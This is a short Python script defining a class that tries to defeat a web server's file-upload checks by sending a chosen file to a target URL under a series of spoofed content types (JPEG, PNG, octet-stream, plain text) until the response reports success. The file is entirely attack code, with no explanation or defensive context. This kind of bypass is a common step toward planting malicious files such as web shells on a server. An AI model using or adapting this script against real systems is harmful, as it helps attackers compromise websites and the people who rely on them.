class ContentTypeBypass:
    def __init__(self, target_url):
        self.target_url = target_url

    def upload_with_spoofed_content_type(self, file_path, spoofed_type):
        with open(file_path, 'rb') as file:
            files = {'file': (file_path, file, spoofed_type)}
            response = requests.post(self.target_url, files=files)
            return response

    def detect_upload_success(self, response):
        if "success" in response.text.lower():
            return True
        return False

    def execute(self, file_path):
        content_types = [
            "image/jpeg",
            "image/png",
            "application/octet-stream",
            "text/plain"
        ]

        for content_type in content_types:
            print(f"Trying to upload {file_path} with content type: {content_type}")
            response = self.upload_with_spoofed_content_type(file_path, content_type)
            if self.detect_upload_success(response):
                print(f"Upload successful with content type: {content_type}")
                return response
            else:
                print(f"Upload failed with content type: {content_type}")

        print("All attempts failed.")
        return None